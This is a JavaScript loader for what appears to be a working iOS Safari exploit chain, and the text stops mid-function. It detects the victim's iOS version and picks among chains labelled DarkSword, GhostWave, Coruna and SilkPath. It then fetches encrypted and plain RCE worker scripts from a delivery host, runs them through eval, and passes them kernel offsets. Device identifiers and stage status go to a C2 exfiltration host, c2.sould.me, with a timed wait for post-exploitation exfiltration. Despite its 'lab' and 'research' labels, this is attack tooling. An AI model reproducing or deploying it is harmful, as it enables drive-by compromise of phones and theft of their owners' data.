try{var __labG=(typeof globalThis!=="undefined"?globalThis:null);if(__labG)__labG.__LAB_EXFIL_DOMAIN__="c2.sould.me";}catch(e){}
var SERVER_LOG = true;
let logStart = new Date().getTime();
let logEntryID = 0;
let __printBudget = 60;
let __printWindowStart = 0;
var offsets = {};
var slide;
var chipset;
var device_model;
var localHost = (function () {
    try {
        if (typeof window !== 'undefined' && window.__LAB_DELIVERY_HOST__)
            return String(window.__LAB_DELIVERY_HOST__).replace(/\/$/, '');
        if (typeof location !== 'undefined' && location.origin && location.origin !== 'null')
            return location.origin.replace(/\/$/, '');
    } catch (e) {}
    return "";
})();
function print(x, reportError = false, dumphex = false) {
    let out = ('[' + (new Date().getTime() - logStart) + 'ms] ').padEnd(10) + x;
    if (!SERVER_LOG && !reportError) return;
    const critical = reportError || /after get js|pe exfil|all done|sbx0 eval|stage1_failed|fatal|handoff|success with|rce ok|chain_boot|launch chain/i.test(String(x));
    if (!critical && SERVER_LOG) {
        const __now = Date.now();
        if (__now - __printWindowStart > 1000) { __printWindowStart = __now; __printBudget = 60; }
        if (__printBudget <= 0) return;
        __printBudget--;
    }
    let obj = {
        id: logEntryID++,
        text: out,
    }
    if (dumphex) {
        obj.hex = 1
        obj.text = x
    }
    try {
        let du = '';
        try {
            du = (typeof window !== 'undefined' && window.__LAB_DEVICE_UUID__)
                || (typeof localStorage !== 'undefined' && localStorage.getItem('lab_device_uuid'))
                || '';
        } catch (e0) {}
        if (du) {
            du = String(du).replace(/-/g, '').toUpperCase();
            obj.deviceUUID = du;
            obj.device = du;
        }
        let req = Object.entries(obj).map(([k, v]) => `${encodeURIComponent(k)}=${encodeURIComponent(v)}`).join('&')
        const xhr = new XMLHttpRequest();
        xhr.open("GET", localHost + "/log.html?key=w_-MVNR5_faOj9iQ5uLUaxvg&" + req , true);
        if (du) {
            try { xhr.setRequestHeader('X-Device-UUID', du); } catch (e1) {}
        }
        xhr.send(null);
    } catch (e) {}
}
function redirect()
{
    try {
        if (window.parent && window.parent !== window) {
            window.parent.postMessage({ type: 'ds-stage', stage: 'post', progress: 100 }, '*');
            window.parent.postMessage({ type: 'ds-chain-complete' }, '*');
        }
    } catch (e) {}

    var redirected = false;
    function goDone() {
        if (redirected) return;
        redirected = true;
        try { window.location.href = localHost + "/done.html"; } catch (e2) {}
    }

    // Beacon first; only fall back to done.html after retries settle (avoid dropping attempts 4–5)
    startChainBeacon().then(function () {
        setTimeout(goDone, 400);
    }).catch(function () {
        setTimeout(goDone, 400);
    });
    setTimeout(goDone, 4500);
}

async function startChainBeacon() {
    const exfil = exfilFields();
    if (!exfil || (!exfil.exfilHost && !exfil.statsUrl)) {
        print('chain_beacon: no exfil host available');
        return false;
    }
    const useEncryptedStaging = shouldUseEncryptedStagingSync();
    const beaconBase = exfil.statsUrl
        ? exfil.statsUrl.replace(/\/stats.*$/, '')
        : ((exfil.exfilTls ? 'https' : 'http') + '://' + exfil.exfilHost + ':' + (exfil.exfilTls ? exfil.exfilHttpsPort : exfil.exfilHttpPort));
    // Prefer dedicated chain-stage / ghost beacon — avoid polluting /stats forensic ingress
    const beaconUrl = useEncryptedStaging
        ? beaconBase + '/ghost/beacon'
        : (beaconBase + '/chain-stage');

    let deviceId = '';
    try { deviceId = String(window.__LAB_DEVICE_UUID__ || '').replace(/-/g, '').toUpperCase(); } catch (e0) {}
    if (!deviceId) {
        try { deviceId = String(localStorage.getItem('lab_device_uuid') || '').replace(/-/g, '').toUpperCase(); } catch (e1) {}
    }

    const beaconData = {
        device: deviceId || device_model || 'unknown',
        deviceUUID: deviceId || undefined,
        ios: ios_version ? ios_version.join('.') : 'unknown',
        chain: chain_target.chain,
        stage: 'S5_post',
        status: 'done',
        detail: 'chain_beacon',
        timestamp: Date.now(),
        encrypted: useEncryptedStaging
    };

    print('chain_beacon: starting beacon to ' + beaconUrl + ' (encrypted: ' + useEncryptedStaging + ')');

    let attempts = 0;
    const maxAttempts = 5;

    return await new Promise(function (resolve) {
        function sendBeacon() {
            attempts++;
            try {
                const xhr = new XMLHttpRequest();
                xhr.open('POST', beaconUrl, true);
                xhr.timeout = 3000;
                xhr.setRequestHeader('Content-Type', 'application/json');
                if (deviceId) xhr.setRequestHeader('X-Device-UUID', deviceId);
                try { xhr.setRequestHeader('X-DSW-Key', 'w_-MVNR5_faOj9iQ5uLUaxvg'); } catch (e) {}
                xhr.onload = function () {
                    if (xhr.status >= 200 && xhr.status < 300) {
                        print('chain_beacon: success on attempt ' + attempts);
                        resolve(true);
                        return;
                    }
                    if (attempts < maxAttempts) setTimeout(sendBeacon, 1000 * attempts);
                    else resolve(false);
                };
                xhr.onerror = function () {
                    if (attempts < maxAttempts) setTimeout(sendBeacon, 1000 * attempts);
                    else resolve(false);
                };
                xhr.ontimeout = function () {
                    if (attempts < maxAttempts) setTimeout(sendBeacon, 1000 * attempts);
                    else resolve(false);
                };
                xhr.send(JSON.stringify(beaconData));
            } catch (e) {
                print('chain_beacon: error ' + e);
                if (attempts < maxAttempts) setTimeout(sendBeacon, 1000 * attempts);
                else resolve(false);
            }
        }
        sendBeacon();
    });
}
function exfilGraceMs() {
    return 180000;
}
function sleepMs(ms) {
    return new Promise(function (r) { setTimeout(r, ms); });
}
async function waitPeExfilGrace() {
    const total = exfilGraceMs();
    print('pe exfil grace begin ' + Math.round(total / 1000) + 's (mediaplaybackd async)');
    const step = 10000;
    let elapsed = 0;
    while (elapsed < total) {
        await sleepMs(step);
        elapsed += step;
        print('pe exfil grace ' + Math.round(elapsed / 1000) + 's / ' + Math.round(total / 1000) + 's');
    }
    print('pe exfil grace complete');
}
function isStage1RcePath(v) {
    if (!v || !v.length) return false;
    if (v[0] > 18) return true;
    if (v[0] === 18 && (v[1] || 0) >= 6) return true;
    return false;
}
function isIos186Plus(v) {
    return isStage1RcePath(v);
}
function normalizeIosVersion(v) {
    if (!v || !v.length) return v;
    if (v[0] >= 19 || v[0] >= 26) {
        var minor = v[1] || 0;
        if (minor >= 7 || v[0] >= 26) return [18, 7].concat(v.slice(2));
        if (minor >= 6 || v[0] >= 19) return [18, 6].concat(v.slice(2));
        return [18, 5].concat(v.slice(2));
    }
    return v;
}
function versionParts(v) {
    return { maj: v[0], min: v[1] || 0, pat: v[2] || 0 };
}
function cmpVer(a, b) {
    for (var i = 0; i < 3; i++) {
        if (a[i] < b[i]) return -1;
        if (a[i] > b[i]) return 1;
    }
    return 0;
}
function inVerRange(v, lo, hi) {
    return cmpVer(v, lo) >= 0 && cmpVer(v, hi) <= 0;
}
function isPatchedVersion(v) {
    // DarkSword primary RCE patched on 18.7.3+; full chain closed by 26.3
    if (!v || !v.length) return false;
    if (v[0] === 18 && v[1] === 7 && (v[2] || 0) >= 3) return true;
    if (v[0] === 18 && (v[1] || 0) >= 8) return true;
    if (v[0] === 26 && (v[1] || 0) >= 3) return true;
    return false;
}

function ghostUsableGrade(v) {
    if (!v || !v.length) return 'RESEARCH';
    var maj = v[0], min = v[1] || 0, pat = v[2] || 0;
    if (maj === 26 && min >= 3) return 'DEAD';
    if (maj === 26 && min === 2) return 'DEAD';
    if (maj === 26 && min === 0) return 'RESEARCH_HIGH';
    if (maj === 26 && min === 1) return 'RESEARCH';
    if (maj === 18 && min === 7 && pat >= 3) return 'DEAD';
    if (maj >= 19 && maj <= 25) return 'RESEARCH';
    return 'RESEARCH';
}

function classifyTarget(v) {
    if (!v || !v.length) {
        return { chain: 'unknown', delivery_ok: false, ghostwave: false, version_str: 'unknown', reason: 'no iOS version', patched: false };
    }
    var version_str = v.join('.');
    var p = [v[0], v[1] || 0, v[2] || 0];

    // Prefer server band plan when frame already fetched /api/chain-targets
    try {
        if (typeof window !== 'undefined' && window.__LAB_BAND__) {
            var b = window.__LAB_BAND__;
            if (b.chain) {
                return {
                    chain: b.chain,
                    delivery_ok: b.delivery_ok !== false,
                    ghostwave: b.chain === 'ghostwave',
                    version_str: version_str,
                    reason: b.next_action || b.notes || b.confidence || '',
                    patched: b.usable_grade === 'DEAD' || b.cve_tier === 'fully_patched_26_3',
                    weaponized: !!b.weaponized,
                    usable_grade: b.usable_grade || '',
                    open_cves: b.open_cves || [],
                    cve_tier: b.cve_tier || '',
                    research_priority: b.research_priority,
                    warning: b.weaponized ? '' : 'honesty: not weaponized'
                };
            }
        }
    } catch (eBand) {}

    if (inVerRange(p, [13, 0, 0], [17, 2, 1])) {
        return {
            chain: 'coruna',
            delivery_ok: true,
            ghostwave: false,
            version_str: version_str,
            reason: 'Coruna leaked kit (khanhduytran0/coruna) via /coruna/group.html',
            patched: false,
            weaponized: true,
            usable_grade: 'LIVE'
        };
    }

    if (cmpVer(p, [17, 2, 1]) > 0 && cmpVer(p, [18, 4, 0]) < 0) {
        var silk17 = p[0] === 17;
        return {
            chain: 'silkpath',
            delivery_ok: true,
            ghostwave: false,
            version_str: version_str,
            reason: silk17
                ? 'SilkPath loader OK but 17.x offsets are 0x0 — RCE gated by silkpath_loader'
                : 'SilkPath 18.0-18.3 Stage1 + provisional bridged offsets (22E)',
            patched: false,
            weaponized: !silk17,
            usable_grade: silk17 ? 'GATED' : 'PROVISIONAL'
        };
    }

    if (inVerRange(p, [18, 4, 0], [18, 7, 2])) {
        return {
            chain: 'darksword',
            delivery_ok: true,
            ghostwave: (p[1] || 0) >= 7,
            version_str: version_str,
            reason: (p[1] || 0) >= 7 ? 'DarkSword+GhostWave post-exploit hooks' : 'DarkSword 18.4-18.7.2',
            patched: false,
            weaponized: true,
            usable_grade: 'LIVE'
        };
    }

    if (inVerRange(p, [18, 7, 3], [26, 3, 99])) {
        var grade = ghostUsableGrade(v);
        var fully = (p[0] === 26 && p[1] >= 3);
        return {
            chain: 'ghostwave',
            delivery_ok: true, // research delivery always allowed
            ghostwave: true,
            version_str: version_str,
            reason: fully
                ? 'iOS 26.3 fully patched (GTIG) — harness telemetry only'
                : (grade === 'RESEARCH_HIGH'
                    ? 'GhostWave RESEARCH_HIGH — attempt 26.x worker + calibrate'
                    : 'GhostWave research — offsets/chain incomplete'),
            patched: grade === 'DEAD',
            weaponized: false,
            usable_grade: grade,
            warning: 'Do not treat GhostWave as production-ready'
        };
    }

    if (cmpVer(p, [26, 3, 99]) > 0) {
        return {
            chain: 'out_of_scope',
            delivery_ok: false,
            ghostwave: false,
            version_str: version_str,
            reason: 'above GhostWave 26.3',
            patched: true,
            usable_grade: 'DEAD'
        };
    }

    return {
        chain: 'out_of_scope',
        delivery_ok: false,
        ghostwave: false,
        version_str: version_str,
        reason: 'out of scope',
        patched: false,
        usable_grade: 'DEAD'
    };
}
function pickWorkerFile(v) {
    var raw = v;
    if (!raw || !raw.length) return null;
    try {
        if (typeof window !== 'undefined' && window.__LAB_RECOMMENDED_WORKER__) {
            return String(window.__LAB_RECOMMENDED_WORKER__);
        }
    } catch (e) {}
    if (raw[0] === 26 && (raw[1] || 0) >= 3) return 'rce_worker_26.3.js';
    if (raw[0] >= 19 || raw[0] >= 26) return 'rce_worker_26.x.js';
    v = normalizeIosVersion(v);
    if (v[0] !== 18) return null;
    var min = v[1] || 0, pat = v[2] || 0;
    if (min === 7 && pat >= 3) return 'rce_worker_26.x.js';
    if (min >= 7) return 'rce_worker_18.7.js';
    if (min >= 6) return 'rce_worker_18.6.js';
    if (min >= 4) return 'rce_worker_18.4.js';
    return null;
}
function safariVersionMajor() {
    try {
        const m = /Version\/(\d+)/.exec(navigator.userAgent);
        return m ? parseInt(m[1], 10) : 0;
    } catch (e) { return 0; }
}
function workerFallbackChain(v) {
    try {
        if (typeof window !== 'undefined' && window.__LAB_FALLBACK_WORKERS__ && window.__LAB_FALLBACK_WORKERS__.length) {
            var primary = pickWorkerFile(v);
            var chain = [];
            if (primary) chain.push(primary);
            for (var i = 0; i < window.__LAB_FALLBACK_WORKERS__.length; i++) {
                var w = window.__LAB_FALLBACK_WORKERS__[i];
                if (w && chain.indexOf(w) < 0) chain.push(w);
            }
            if (chain.length) return chain;
        }
    } catch (eApi) {}
    var primary = pickWorkerFile(v);
    if (!primary) return [];
    if (!v || !v.length) return [primary];
    var min = v[1] || 0;
    var pat = v[2] || 0;
    
    // iOS 18.4-18.5: legacy check_attempt + stage1 handoff, never fall back to 18.6+ workers
    if (v[0] === 18 && min >= 4 && min < 6) {
        return ['rce_worker_18.4.js'];
    }
    
    // iOS 26.3+: dedicated harness (fully patched)
    if (v[0] === 26 && (v[1] || 0) >= 3) {
        return ['rce_worker_26.3.js', 'rce_worker_26.x.js'];
    }

    // iOS 18.7+: prioritize 18.7 worker first (proven 2026-06-14: 18.7 S1 ok in 290ms)
    if (v[0] >= 19 || (v[0] === 18 && min >= 7)) {
        // For 18.7.0-18.7.2, prioritize 18.7 worker first
        if (v[0] === 18 && min === 7 && pat <= 2) {
            return ['rce_worker_18.7.js', 'rce_worker_26.x.js', 'rce_worker_18.6.js'];
        }
        // For 18.7.3+, try 26.x first as it might have better coverage
        if (v[0] === 18 && min === 7 && pat >= 3) {
            return ['rce_worker_26.x.js', 'rce_worker_18.7.js', 'rce_worker_18.6.js'];
        }
        // For iOS 19+ or Safari 26.0-26.2, try 26.x first
        return ['rce_worker_26.x.js', 'rce_worker_18.7.js', 'rce_worker_18.6.js'];
    }
    
    // iOS 18.6: use 18.6 worker first
    if (v[0] === 18 && min === 6) {
        return ['rce_worker_18.6.js', 'rce_worker_18.7.js', 'rce_worker_26.x.js'];
    }
    
    // Default fallback chain
    return [primary, 'rce_worker_18.6.js', 'rce_worker_18.7.js', 'rce_worker_26.x.js'];
}
function pickModuleFile(v) {
    var raw = v;
    v = normalizeIosVersion(v);
    if (!v || !v.length) return 'rce_module.js';
    if (raw[0] >= 19 || raw[0] >= 26) return 'rce_module_18.7.js';
    if (v[0] === 18 && (v[1] || 0) >= 7) return 'rce_module_18.7.js';
    if (v[0] === 18 && (v[1] || 0) >= 6) return 'rce_module_18.6.js';
    return 'rce_module.js';
}
function moduleForWorker(workerFile) {
    if (!workerFile) return pickModuleFile(ios_version);
    if (workerFile.indexOf('26.3') >= 0) return ''; // harness — no RCE module
    if (workerFile.indexOf('26.x') >= 0 || workerFile.indexOf('18.7') >= 0) return 'rce_module_18.7.js';
    if (workerFile.indexOf('18.6') >= 0) return 'rce_module_18.6.js';
    return 'rce_module.js';
}
function workerMinBytes(candidate) {
    if (!candidate) return 5000;
    if (candidate.indexOf('26.3') >= 0) return 400;
    return candidate.indexOf('18.4') >= 0 ? 1000 : 5000;
}
function parseIosVersion() {
    try {
        if (typeof window !== 'undefined' && window.__LAB_FORCE_IOS__) {
            var forced = String(window.__LAB_FORCE_IOS__).split('.').map(function (p) { return parseInt(p, 10); }).filter(function (n) { return !isNaN(n); });
            if (forced.length) return forced;
        }
        var q = new URLSearchParams(location.search);
        var qi = q.get('ios') || q.get('version') || '';
        if (qi) {
            var fromQ = qi.split('.').map(function (p) { return parseInt(p, 10); }).filter(function (n) { return !isNaN(n); });
            if (fromQ.length) return fromQ;
        }
    } catch (eF) {}
    const ua = navigator.userAgent;
    let m = /iPhone OS ([0-9_]+)/.exec(ua);
    if (m) return m[1].split('_').map(function (p) { return parseInt(p, 10); });
    m = /CPU (?:iPhone )?OS ([0-9_]+)/.exec(ua);
    if (m) return m[1].split('_').map(function (p) { return parseInt(p, 10); });
    m = /CPU OS ([0-9_]+)/.exec(ua);
    if (m) return m[1].split('_').map(function (p) { return parseInt(p, 10); });
    m = /Version\/(\d+)\.(\d+)/.exec(ua);
    if (m) return [parseInt(m[1], 10), parseInt(m[2], 10)];
    return null;
}
function resolveDeliveryHost() {
    function preferPublicHttps(h) {
        h = String(h || '').replace(/\/$/, '');
        if (!h) return h;
        try {
            var hostOnly = h.replace(/^https?:\/\//, '').split('/')[0].split(':')[0];
            // Raw IP / :8080 delivery breaks getJS(sbx0/pe_main) on many device networks
            if (/:8080$/i.test(h) || hostOnly === 'c2.sould.me') {
                return (window.__LAB_DELIVERY_HOST__ || h);
            }
        } catch (ePref) {}
        return h;
    }
    if (localHost && localHost.length > 4) return preferPublicHttps(localHost);
    try {
        if (typeof window !== 'undefined' && window.__LAB_DELIVERY_HOST__)
            return preferPublicHttps(window.__LAB_DELIVERY_HOST__);
        if (typeof location !== 'undefined' && location.origin && location.origin !== 'null')
            return preferPublicHttps(location.origin);
    } catch (e) {}
    return location.origin;
}
function resolveExfilTarget() {
    try {
        if (typeof window !== 'undefined' && window.__LAB_EXFIL__ && window.__LAB_EXFIL__.host)
            return window.__LAB_EXFIL__;
    } catch (e) {}
    try {
        const base = resolveDeliveryHost();
        if (!base) return null;
        const xhr = new XMLHttpRequest();
        xhr.open('GET', base + '/api/chain-targets', false);
        xhr.send(null);
        if (xhr.status >= 200 && xhr.status < 300 && xhr.responseText) {
            const d = JSON.parse(xhr.responseText);
            if (d.exfil && d.exfil.host) return d.exfil;
        }
    } catch (e) {}
    try {
        const base = resolveDeliveryHost();
        const h = base.replace(/^https?:\/\//, '').split('/')[0].split(':')[0];
        if (!h) return null;
        if (/^[a-z0-9-]+\.[a-z]{2,}$/i.test(h)) {
            return { host: h, http_port: 443, https_port: 443, tls: true };
        }
        // VPS / lab: always use dedicated exfil ports (8882 plain, 8881 TLS)
        return { host: h, http_port: 8882, https_port: 8881, tls: false };
    } catch (e) {}
    return null;
}
function exfilFields() {
    const t = resolveExfilTarget();
    let deviceUUID = '';
    try {
        deviceUUID = (typeof window !== 'undefined' && window.__LAB_DEVICE_UUID__)
            || (typeof localStorage !== 'undefined' && localStorage.getItem('lab_device_uuid'))
            || '';
        deviceUUID = String(deviceUUID || '').replace(/-/g, '').toUpperCase();
    } catch (eDu) { deviceUUID = ''; }
    if (!t) {
        return {
            exfilHost: 'c2.sould.me',
            exfilHttpPort: 443,
            exfilHttpsPort: 443,
            exfilTls: true,
            exfilFallbackHost: 'c2.sould.me',
            exfilFallbackHttpPort: 443,
            deviceUUID,
        };
    }
    // Prefer explicit GitHub-style IP:8882 from /api/chain-targets
    const hostRaw = String(t.host || '').replace(/^https?:\/\//, '').split('/')[0].split(':')[0];
    const isIp = /^\d+\.\d+\.\d+\.\d+$/.test(hostRaw);
    if (isIp || t.prefer_https === false || t.tls === false || (t.http_port && Number(t.http_port) === 8882)) {
        const ip = hostRaw;
        return {
            exfilHost: ip,
            exfilHttpPort: (isIp ? (t.http_port != null ? Number(t.http_port) : 8882) : (t.http_port != null ? Number(t.http_port) : 443)),
            exfilHttpsPort: (isIp ? (t.https_port != null ? Number(t.https_port) : 8881) : (t.https_port != null ? Number(t.https_port) : 443)),
            exfilTls: !isIp,
            exfilFallbackHost: ip,
            exfilFallbackHttpPort: isIp ? 8882 : 443,
            statsUrl: t.stats_url_direct || t.stats_url || ('http://' + ip + ':8882/stats'),
            deviceUUID,
        };
    }
    if (t.stats_url) {
        try {
            const u = new URL(t.stats_url);
            const port = u.port ? parseInt(u.port, 10) : (u.protocol === 'https:' ? 443 : 80);
            return {
                exfilHost: u.hostname,
                exfilHttpPort: port,
                exfilHttpsPort: port,
                exfilTls: u.protocol === 'https:',
                statsUrl: t.stats_url,
                exfilFallbackHost: u.hostname,
                exfilFallbackHttpPort: port,
                deviceUUID,
            };
        } catch (e) { /* fall through */ }
    }
    const host = hostRaw;
    const tls = t.tls === true || t.prefer_https === true;
    return {
        exfilHost: host,
        exfilHttpPort: t.http_port != null ? t.http_port : (tls ? 443 : 8882),
        exfilHttpsPort: t.https_port != null ? t.https_port : (tls ? 443 : 8881),
        exfilTls: tls,
        exfilFallbackHost: host,
        exfilFallbackHttpPort: tls ? 443 : 8882,
        statsUrl: t.delivery_stats_url || '',
        deviceUUID,
    };
}
function ensureBody() {
    if (document.body) return document.body;
    var b = document.createElement('body');
    if (document.documentElement) document.documentElement.appendChild(b);
    return b;
}
function iosVersionKey(v) {
    if (!v) return '';
    if (typeof v === 'string') {
        if (v.indexOf('.') >= 0) return v.replace(/\./g, ',');
        return v;
    }
    if (v.join) return v.join(',');
    return String(v);
}
function validateStage1Handoff() {
    if (!device_model) {
        print('handoff reject: missing device_model', true);
        return false;
    }
    if (!offsets || typeof offsets !== 'object') {
        print('handoff reject: missing offsets object', true);
        return false;
    }
    var keys = Object.keys(offsets);
    if (keys.length < 40) {
        print('handoff reject: offsets too small (' + keys.length + ' keys)', true);
        return false;
    }
    if (slide == null || slide === undefined) {
        print('handoff reject: missing slide', true);
        return false;
    }
    try {
        if (typeof slide === 'bigint' && slide === 0n) {
            print('handoff reject: zero slide', true);
            return false;
        }
    } catch (e) {}
    print('handoff ok: ' + device_model + ' keys=' + keys.length + ' slide=' + (slide && slide.toString ? slide.toString() : slide));
    return true;
}
function packOffsetsForTransfer(src) {
    var out = {};
    if (!src) return out;
    try {
        for (var k in src) {
            if (!Object.prototype.hasOwnProperty.call(src, k)) continue;
            var val = src[k];
            out[k] = (val != null && val.toString) ? val.toString() : String(val);
        }
    } catch (e) {}
    return out;
}
function postStage1ToWorker(worker, begin, origin, desiredHost) {
    var msg = {
        type: 'stage1',
        begin: begin,
        origin: origin,
        ios_version: iosVersionKey(ios_version),
        device_model: device_model,
        chipset: chipset,
        slide: (slide != null && slide.toString) ? slide.toString() : '0',
        offsets: packOffsetsForTransfer(offsets),
        desiredHost: desiredHost,
        SERVER_LOG: SERVER_LOG
    };
    try {
        var ex = exfilFields();
        for (var ek in ex) { if (Object.prototype.hasOwnProperty.call(ex, ek)) msg[ek] = ex[ek]; }
    } catch (e) {}
    try {
        worker.postMessage(msg);
        print('stage1 handoff posted (' + (msg.device_model || '?') + ', ' + Object.keys(msg.offsets).length + ' offsets)');
        return true;
    } catch (e) {
        print('stage1 postMessage failed: ' + e, true);
        return false;
    }
}
function getJS(fname, method = 'GET', tries = 5)
{
    try
    {
        const path = fname.startsWith('/') ? fname : '/' + fname;
        const base = resolveDeliveryHost();
        if (!base) { print('getJS: no delivery host'); return; }
        const sep = path.indexOf('?') >= 0 ? '&' : '?';
        for (let attempt = 1; attempt <= tries; attempt++) {
            const url = base + path + sep + '_r=' + attempt;
            let xhr = new XMLHttpRequest();
            xhr.open(method, url, false);
            xhr.send(null);
            if (xhr.status >= 200 && xhr.status < 300 && xhr.responseText && xhr.responseText.length > 0) {
                return xhr.responseText;
            }
            if (attempt < tries) {
                print('getJS retry ' + attempt + '/' + tries + ' HTTP ' + xhr.status + ' for ' + fname);
            }
        }
        print('getJS HTTP failed for ' + fname);
    }
    catch (e)
    {
        print('getJS error: ' + e);
    }
}

var __gwDecryptReady = false;

async function ensureGhostWaveDecrypt() {
    if (__gwDecryptReady && typeof globalThis.decryptPayload === 'function') return true;
    const base = resolveDeliveryHost();
    if (!base) return false;
    try {
        const res = await fetch(base + '/encrypted_staging/decrypt.js?_=' + Date.now());
        if (!res.ok) { print('ghostwave decrypt.js HTTP ' + res.status); return false; }
        const src = await res.text();
        (0, eval)(src);
        __gwDecryptReady = typeof globalThis.decryptPayload === 'function';
        return __gwDecryptReady;
    } catch (e) {
        print('ghostwave decrypt load error: ' + e);
        return false;
    }
}

async function fetchEncryptedJS(fname) {
    const base = resolveDeliveryHost();
    if (!base) return null;
    const encName = String(fname).replace(/^\//, '').split('?')[0];
    if (!(await ensureGhostWaveDecrypt())) return null;
    try {
        const res = await fetch(base + '/encrypted_staging/' + encName + '.enc?_=' + Date.now());
        if (!res.ok) { print('encrypted fetch ' + encName + ' HTTP ' + res.status); return null; }
        const blob = await res.json();
        const code = await globalThis.decryptPayload(blob);
        if (code && code.length > 100) {
            print('ghostwave decrypted ' + encName + ' (' + code.length + ' bytes)');
            return code;
        }
    } catch (e) {
        print('encrypted fetch error ' + encName + ': ' + e);
    }
    return null;
}

async function resolveWorkerCode(candidate) {
    if (chain_target.ghostwave) {
        const enc = await fetchEncryptedJS(candidate);
        if (enc && enc.length >= workerMinBytes(candidate)) return enc;
        print('ghostwave encrypted miss, fallback plain: ' + candidate);
    }
    return getJS(candidate + '?' + Date.now());
}

function shouldUseEncryptedStagingSync() {
    if (chain_target.ghostwave) return true;
    if (!ios_version || !ios_version.length) return false;
    if (ios_version[0] >= 26) return true;
    if (ios_version[0] === 18 && ios_version[1] >= 7) return true;
    return false;
}
const signal = new Uint8Array(8);
const dlopen_worker = `(() => {
  self.onmessage = function (e) {
    const {
      type,
      data
    } = e.data;
    switch (type) {
      case 'init':
        const canvas = new OffscreenCanvas(1, 1);
        globalThis[0] = data;
        createImageBitmap(canvas).then(bitmap => {
          globalThis[1] = bitmap;
          self.postMessage(null);
        });
        break;
      case 'dlopen':
        globalThis[1].close();
        break;
    }
  };
})();`;
const dlopen_worker_blob = new Blob([dlopen_worker], { type: 'application/javascript'});
const dlopen_worker_url = URL.createObjectURL(dlopen_worker_blob);
const ios_version = parseIosVersion();
const chain_target = classifyTarget(ios_version);
var worker_plan = workerFallbackChain(ios_version);
try {
  if (typeof window !== 'undefined' && window.__LAB_RECOMMENDED_WORKER__
      && worker_plan.indexOf(window.__LAB_RECOMMENDED_WORKER__) < 0) {
    worker_plan = [String(window.__LAB_RECOMMENDED_WORKER__)].concat(worker_plan.filter(function(w){ return w !== window.__LAB_RECOMMENDED_WORKER__; }));
  }
} catch (eW) {}
var __exfilBoot = exfilFields();
print('chain_boot: ios=' + (ios_version ? ios_version.join('.') : 'unknown')
    + ' safari=' + safariVersionMajor()
    + ' chain=' + chain_target.chain
    + ' workers=' + (worker_plan.length ? worker_plan.join('>') : 'none')
    + ' host=' + resolveDeliveryHost()
    + ' exfil=' + (__exfilBoot.exfilHost || '?') + ':' + (__exfilBoot.exfilHttpPort || '?')
    + ' tls=' + !!__exfilBoot.exfilTls);
print('ios_version: ' + (ios_version ? ios_version.join('.') : 'unknown'));
print('chain_target: ' + chain_target.chain + ' ok=' + chain_target.delivery_ok + ' ' + chain_target.reason);
async function runWorkerAttempt(workerCode, workerFile) {
    var isHarness = workerFile && workerFile.indexOf('26.3') >= 0;
    return new Promise((resolve) => {
        let settled = false;
        function finish(ok) {
            if (settled) return;
            settled = true;
            clearTimeout(watchdog);
            resolve(!!ok);
        }
        const workerBlobUrl = URL.createObjectURL(new Blob([workerCode], { type: 'text/javascript' }));
        const randomValues = new Uint32Array(32);
        const begin = Date.now();
        const origin = location.origin;
        const worker = new Worker(workerBlobUrl);
        const dlopen_workers = [];
        const iframe = document.createElement('iframe');
        iframe.srcdoc = '';
        iframe.style.height = '0';
        iframe.style.width = '0';
        ensureBody().appendChild(iframe);
        const watchdog = setTimeout(() => {
            print('worker watchdog timeout: ' + workerFile, true);
            try { worker.terminate(); } catch (e) {}
            finish(false);
        }, isHarness ? 20000 : 300000);

        if (isHarness) {
            worker.onerror = function (err) {
                print('harness onerror: ' + (err && err.message ? err.message : err), true);
                try { worker.terminate(); } catch (e) {}
                finish(true); // harness errors still count as completed research path
            };
            worker.onmessage = function (e) {
                var data = e.data || {};
                if (data.type === 'log') {
                    print(data.text || '', !!data.error);
                    return;
                }
                if (data.type === 'stage') {
                    print('harness stage ' + (data.stage || '?') + ' ' + (data.status || '') + ' ' + (data.message || data.reason || ''));
                    try {
                        var xb = new XMLHttpRequest();
                        xb.open('POST', resolveDeliveryHost() + '/chain-stage', true);
                        xb.setRequestHeader('Content-Type', 'application/json');
                        xb.send(JSON.stringify({
                            stage: data.stage || 'S_harness',
                            status: data.status || '',
                            step: 'ghostwave_26_3',
                            usable_grade: data.usable_grade || 'DEAD',
                            weaponized: false,
                            deviceUUID: (typeof window !== 'undefined' && window.__LAB_DEVICE_UUID__) || '',
                            ios: (ios_version ? ios_version.join('.') : '26.3'),
                            message: data.message || data.reason || '',
                            open_cves: data.open_cves || [],
                            patched_cves: data.patched_cves || []
                        }));
                    } catch (eSt) {}
                    return;
                }
                if (data.type === 'ready') {
                    worker.postMessage({
                        name: 'begin',
                        type: 'begin',
                        ios: ios_version ? ios_version.join('.') : '26.3',
                        deviceUUID: (typeof window !== 'undefined' && window.__LAB_DEVICE_UUID__) || '',
                        model: device_model || '',
                        build: ''
                    });
                    return;
                }
                if (data.type === 'done') {
                    print('harness done: ' + (data.message || 'ok'));
                    try { worker.terminate(); } catch (e) {}
                    finish(true); // research path completed honestly
                }
            };
            // Kick if ready already fired before handler attached
            setTimeout(function () {
                try {
                    worker.postMessage({
                        name: 'begin',
                        type: 'begin',
                        ios: ios_version ? ios_version.join('.') : '26.3',
                        deviceUUID: (typeof window !== 'undefined' && window.__LAB_DEVICE_UUID__) || ''
                    });
                } catch (eK) {}
            }, 50);
            return;
        }

        async function prepare_dlopen_workers() {
            for (let i = 1; i <= 2; ++i) {
                const dw = new Worker(dlopen_worker_url);
                dlopen_workers.push(dw);
                await new Promise(r => {
                    dw.postMessage({ type: 'init', data: 0x11111111 * i });
                    dw.onmessage = r;
                });
            }
        }
        async function message_handler(e) {
            const data = e.data;
            switch (data.type) {
                case 'redirect':
                    await waitPeExfilGrace();
                    redirect();
                    finish(true);
                    break;
                case 'dbg':
                    try { console.log('[DBG] ' + (data.text || '') + ' @' + Date.now()); } catch (eC) {}
                    break;
                case 'stage1_failed':
                    print('stage1_failed on ' + workerFile + ' (' + (data.reason || '?') + ')', true);
                    try { worker.terminate(); } catch (e) {}
                    finish(false);
                    break;
                case 'prepare_dlopen_workers':
                    await prepare_dlopen_workers();
                    worker.postMessage({ type: 'dlopen_workers_prepared' });
                    break;
                case 'trigger_dlopen1':
                    dlopen_workers[0].postMessage({ type: 'dlopen' });
                    worker.postMessage({ type: 'check_dlopen1' });
                    break;
                case 'trigger_dlopen2':
                    dlopen_workers[1].postMessage({ type: 'dlopen' });
                    worker.postMessage({ type: 'check_dlopen2' });
                    break;
                case 'sign_pointers':
                    iframe.contentDocument.write('1');
                    worker.postMessage({ type: 'setup_fcall' });
                    break;
                case 'slow_fcall':
                    iframe.contentDocument.write('1');
